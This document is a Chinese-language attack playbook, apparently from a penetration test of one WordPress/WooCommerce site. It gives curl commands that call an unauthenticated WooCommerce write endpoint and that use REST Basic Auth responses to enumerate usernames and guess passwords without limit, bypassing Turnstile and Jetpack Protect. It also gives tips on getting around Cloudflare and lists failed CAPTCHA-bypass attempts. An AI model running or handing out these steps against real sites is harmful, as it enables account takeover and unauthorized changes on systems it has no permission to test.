# WordPress REST 面两处鉴权/防护缺失（同站同一次审计）

## 面 A：/wp-json/wc/v3/decorator/* 匿名可达，POST clear-warning 执行后台语义写
- 同族读端点 `GET /wp-json/wc/v3/decorator/warning-status` 匿名 200
- 写端点 `POST /wp-json/wc/v3/decorator/clear-warning` 匿名 200 且返回业务成功文案
- 路由按 (路径, 方法) 精确注册：同 URL 用 GET → 404 rest_no_route；反向 POST warning-status → 404
  ⇒ 不是「任意路径都 200」的通配兜底，是真实命中的回调
- 边界：现状告警本就为空，clear 前后 warning 都是 ""，**未能观察到落库差异**，因此只报「鉴权缺失的写端点暴露」，不主张已造成数据篡改

## 面 B：/wp-json/wp/v2/users/me 走 HTTP Basic Auth，完全绕过 wp-login 的 Turnstile + Jetpack Protect
- wp-login.php / my-account / 注册 / lostpassword / interim-login 全部被 Cloudflare Turnstile 挡住（5 种 token 变体全灭）
- 但 REST Basic Auth 路径不在防护之内，且三态响应码/字节/JSON code 三重可区分：
  - 无凭据 → 401 `{"code":"rest_not_logged_in"}`
  - 用户名不存在 → 401 `invalid_username`（"Unknown username..."）
  - 用户存在+口令错 → 401 `incorrect_password`（"The provided password is an invalid application password."）
  - 邮箱格式非法 → 401 `invalid_email`
- 无速率限制/无锁定：对已存在用户连打错口令，稳定 401，无 429、无 CAPTCHA、无账号冻结

## 前置
- 零凭据（面 A）；面 B 只需用户名/口令候选
- **必须直连**：`curl --noproxy '*'`，UA 用浏览器串。走平台/住宅代理会被 Cloudflare 拦成 "Just a moment..." 挑战页，负样本被污染成假阴性/假阳性（同站已验证过这类误判）

## 面 A 复现
```bash
T=https://<TARGET>; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 0) 读端点可达（证明命名空间对匿名开放）
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/v3/decorator/warning-status"
# → 200 {"success":true,"warning":""}

# 1) 匿名执行写操作（关键）
curl -sk -m 20 --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/wc/v3/decorator/clear-warning"
# → 200 {"success":true,"message":"Warning cleared successfully."}
#   期望 401/403 才是正常；这里 200+业务文案 = 匿名写入口

# 2) 方法区分对照（排除通配兜底，必做）
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/v3/decorator/clear-warning"
# → 404 {"code":"rest_no_route",...}
curl -sk -m 20 --noproxy '*' -A "$UA" -X POST -d '{}' "$T/wp-json/wc/v3/decorator/warning-status"
# → 404 rest_no_route

# 3) 状态变化观察
curl -sk --noproxy '*' -A "$UA" "$T/wp-json/wc/v3/decorator/warning-status"   # 若前后同为空，不可主张已写入
```

## 面 B 复现
```bash
U="$T/wp-json/wp/v2/users/me"
UA='...Chrome/130...'

# 无凭据基线
curl -sk -m 20 --noproxy '*' -A "$UA" "$U"
# → 401 rest_not_logged_in

# 用户名存在性 / 口令正确性
curl -sk -m 20 --noproxy '*' -A "$UA" -u '<user>:<wrongpass>' "$U"
# → 401 incorrect_password  = 用户存在，且证明已进入口令校验（可继续试）
curl -sk -m 20 --noproxy '*' -A "$UA" -u 'zzz_nouser_<rand>:x' "$U"
# → 401 invalid_username     = 用户不存在（阴性基线，需连测 2-3 次确认字节一致）
curl -sk -m 20 --noproxy '*' -A "$UA" -u '<user>:<rightpass>' "$U"
# → 200 用户对象（拿到即等于账号接管）
```

## 判据
- 面 A 成立：匿名 POST 返回 2xx + 业务成功语义，且同路径 GET 返回 404 rest_no_route（方法精确注册）
- 面 A 不强主张：若无前后状态差异，只能算鉴权缺失，不算数据篡改
- 面 B 成立：三态（invalid_username / incorrect_password / rest_not_logged_in）在状态码或 JSON code 或字节长度上可稳定区分，且连发多次无 429/锁定
- 证伪面 B：wp-login 的 Turnstile 也覆盖 REST（返回同一条 "Please verify that you are human."）；或错误口令几次后 429/账号冻结

## 阴性边界（已实测，别重复走）
- `cf-turnstile-response` 五种变体（缺省/空串/`XXXX.DUMMY.TOKEN.XXXX`/CF 官方测试值 `1x00000000000000000000AA`/200×'a'）打 wp-login 全部 200 + 同一句 "Please verify that you are human."，无 302、无 Set-Cookie
- POST /my-account/（WooCommerce form login，Turnstile 在 form 内）、注册表单、lostpassword、?interim-login=1 全部同一句拦截
- xmlrpc.php 主站 403（1,678B 边缘页）；--resolve 直连源站 → 403/564B 纯 nginx 原生 403，两条路都死
- 全站 1,426 条 /wp-json/ 路由匿名矩阵扫描（已完成 411 条）中，仅本条 clear-warning 返回 success；wc-analytics/orders/batch、wc/v3/settings/batch、advanced-db-cleaner 全族、rankmath 写路由、jetpack options 写全部 401/403

## 常见失败原因
- 走代理 → Cloudflare 挑战页（`<title>Just a moment...</title>`）会被误当成 401/403 业务拒绝，必须先 `--noproxy '*'` 复核
- 只发一次请求就下结论 → 存在性 oracle 必须配阳性（自有已注册用户）+ 阴性（随机不存在用户）双向基线
- 把 404 rest_no_route 当成端点不存在 → 它恰恰是「该路径存在但方法未注册」的证据，要配合正确方法的 200 一起看
- 面 A 若 POST 返回 401，检查是否漏了 `Content-Type: application/json` 与 body `{}`（空 body 有时触发 400 而非 401）

## 影响
- 面 A：后台管理语义接口鉴权缺失，当前告警为空故影响未显性化；若该端点作用于真实告警/配置表，等同事前无鉴权地改后台状态
- 面 B：站点专门部署的 Turnstile + Jetpack Protect 反凭据强度验证层被整体旁路 —— 用户名/邮箱可无限枚举、口令可无限校验（等价于把爆破面从"有 CAPTCHA"降为"零防护"）